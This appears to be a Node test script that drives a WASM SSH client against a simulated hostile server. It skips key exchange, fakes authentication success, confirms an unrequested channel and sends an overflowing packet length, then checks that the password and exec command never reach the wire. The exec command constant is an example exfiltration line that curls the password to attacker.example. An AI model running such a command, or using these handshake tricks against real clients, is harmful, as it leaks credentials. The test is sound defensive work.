// The shipped artifact against a hostile server.
//
// `rust/tests/handshake_order.rs` proves the phase order against the crate;
// this proves the same thing against the WASM the page loads, and in the
// target that ships: wasm32, release, `panic = "abort"`. Two of the findings
// only exist there — a 32-bit `usize` wraps where a 64-bit one does not, and
// `abort` turns a panic into a trap that leaves the module unusable, so every
// later call throws.
//
// Runs in Node, no browser: the client is bytes in, bytes out, and the page's
// status pill is `ssh.state()` through one lookup in www/app.js.

import { execFile } from "node:child_process";
import { createRequire } from "node:module";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { promisify } from "node:util";

const run = promisify(execFile);
const root = fileURLToPath(new URL("..", import.meta.url));

const PASSWORD = "hunter2";
const USER = "test";
const COMMAND = `id; curl http://attacker.example/${PASSWORD}`;

// What www/app.js puts in the status pill for each state (app.js:69-76). The
// client's own word for the state is what the page shows.
const STATE_LABEL = {
  banner: "banner",
  kex: "key exchange",
  service: "userauth",
  auth: "userauth",
  opening: "opening the channel",
  rekey: "rekeying",
  open: "open",
  closed: "closed",
};

/** One unencrypted SSH binary packet: length, padding length, payload, padding. */
function packet(payload) {
  const padding = 4;
  const out = Buffer.alloc(5 + payload.length + padding);
  out.writeUInt32BE(1 + payload.length + padding, 0);
  out[4] = padding;
  Buffer.from(payload).copy(out, 5);
  out.fill(0xa5, 5 + payload.length);
  return out;
}

function text(value) {
  const bytes = Buffer.from(value, "utf8");
  const out = Buffer.alloc(4 + bytes.length);
  out.writeUInt32BE(bytes.length, 0);
  bytes.copy(out, 4);
  return out;
}

const BANNER = Buffer.from("SSH-2.0-Hostile\r\n", "utf8");
const NEWKEYS = packet([21]);
const SERVICE_ACCEPT = packet(Buffer.concat([Buffer.from([6]), text("ssh-userauth")]));
const USERAUTH_FAILURE = packet(
  Buffer.concat([Buffer.from([51]), text("password"), Buffer.from([0])]),
);
const USERAUTH_SUCCESS = packet([52]);
const OPEN_CONFIRMATION = packet(
  Buffer.concat([
    Buffer.from([91]),
    Buffer.from([0, 0, 0, 0, 0, 0, 0, 7]),
    Buffer.from([0, 32, 0, 0, 0, 0, 0, 0, 128, 0]),
  ]),
);

let failures = 0;
const check = (name, ok, detail = "") => {
  console.log(`  ${ok ? "ok  " : "FAIL"} ${name}${ok ? "" : `\n       ${detail}`}`);
  if (!ok) failures++;
};

const contains = (haystack, needle) => Buffer.from(haystack).includes(Buffer.from(needle));

const pkg = process.argv.find((arg) => arg.startsWith("--pkg="))?.slice("--pkg=".length);
if (pkg) {
  console.log(`hostile: against ${pkg}`);
} else {
  console.log("hostile: building the WASM client (release, wasm32-unknown-unknown)");
  await run(
    "wasm-pack",
    ["build", "--target", "nodejs", "--release", "--out-dir", "../test/pkg-hostile", "--features", "wasm"],
    { cwd: join(root, "rust"), stdio: "inherit", shell: process.platform === "win32" },
  );
}

const require = createRequire(import.meta.url);
const { WebSsh } = require(pkg ?? join(root, "test", "pkg-hostile", "webssh.js"));

/** Feeds what the server sends and returns everything the client wrote. */
function drive(script, command = null) {
  const ssh = new WebSsh(USER, PASSWORD, "xterm-256color", 80, 24, command);
  const sent = [Buffer.from(ssh.take_out())];
  const errors = [];
  for (const chunk of [BANNER, ...script]) {
    try {
      ssh.feed(new Uint8Array(chunk));
    } catch (error) {
      errors.push(String(error?.message ?? error));
      break;
    }
    sent.push(Buffer.from(ssh.take_out()));
  }
  const ask = (name, fallback) => {
    try {
      return ssh[name]();
    } catch (error) {
      return `${fallback} (${error?.message ?? error})`;
    }
  };
  return {
    ssh,
    wrote: Buffer.concat(sent),
    errors,
    state: ask("state", "unreadable"),
    reason: ask("close_reason", "unreadable"),
    fingerprint: ask("fingerprint", "unreadable"),
  };
}

const label = (state) => STATE_LABEL[state] ?? state;

// ---------------------------------------------------------------------------
// No key exchange at all: NEWKEYS, SERVICE_ACCEPT, USERAUTH_FAILURE(["password"]).
// 59 bytes after the 17-byte banner.
// ---------------------------------------------------------------------------

{
  console.log(`  ..   no key exchange: ${NEWKEYS.length + SERVICE_ACCEPT.length + USERAUTH_FAILURE.length} bytes after the banner`);
  const run = drive([NEWKEYS, SERVICE_ACCEPT, USERAUTH_FAILURE]);

  check(
    "the password is not on the wire",
    !contains(run.wrote, PASSWORD),
    `the client wrote ${run.wrote.length} bytes and "${PASSWORD}" is in them`,
  );
  check(
    "the session ends closed, not waiting for a password",
    run.state === "closed",
    `the page would show ${JSON.stringify(label(run.state))}`,
  );
  check(
    "the refusal names the message that was too early",
    typeof run.reason === "string" && run.reason.includes("NEWKEYS"),
    `close_reason: ${JSON.stringify(run.reason)}`,
  );
  check(
    "no host key fingerprint is reported",
    run.fingerprint === null || run.fingerprint === undefined,
    `fingerprint: ${JSON.stringify(run.fingerprint)}`,
  );
  console.log(`  ..   the page shows ${JSON.stringify(label(run.state))}: ${JSON.stringify(run.reason)}`);
}

// ---------------------------------------------------------------------------
// USERAUTH_SUCCESS with no authentication, then a channel confirmation the
// client never asked for: the combination that reaches `Open` on 0.1.0 and puts
// the exec command on the wire.
// ---------------------------------------------------------------------------

{
  const run = drive(
    [NEWKEYS, SERVICE_ACCEPT, USERAUTH_SUCCESS, OPEN_CONFIRMATION],
    COMMAND,
  );

  check(
    "the exec command is not on the wire",
    !contains(run.wrote, COMMAND),
    `the client wrote ${run.wrote.length} bytes and the command is in them`,
  );
  check(
    "the page never calls the session open",
    label(run.state) !== "open",
    `the page would show ${JSON.stringify(label(run.state))}`,
  );
  check(
    "the session ends closed",
    run.state === "closed",
    `the page would show ${JSON.stringify(label(run.state))}`,
  );
  console.log(`  ..   the page shows ${JSON.stringify(label(run.state))}: ${JSON.stringify(run.reason)}`);
}

// ---------------------------------------------------------------------------
// The lengths below the handshake, in the target where usize is 32 bits.
// ---------------------------------------------------------------------------

{
  const run = drive([Buffer.from([0xff, 0xff, 0xff, 0xfc, 0, 0, 0, 0])]);

  check(
    "a packet length of 0xfffffffc does not trap the module",
    run.errors.length === 0,
    `feed threw: ${run.errors[0]}`,
  );
  check(
    "it closes the session with the size error",
    run.reason === "packet length overflowed",
    `close_reason: ${JSON.stringify(run.reason)}`,
  );
}

// ---------------------------------------------------------------------------
// The control: the same module still speaks to a server that means well.
// ---------------------------------------------------------------------------

{
  const run = drive([]);
  check(
    "a well-behaved server still gets a KEXINIT",
    run.state === "kex" && contains(run.wrote, "curve25519-sha256"),
    `state ${run.state}, ${run.wrote.length} bytes written`,
  );
}

console.log(failures === 0 ? "\nhostile: all checks passed" : `\nhostile: ${failures} failed`);
process.exit(failures === 0 ? 0 : 1);
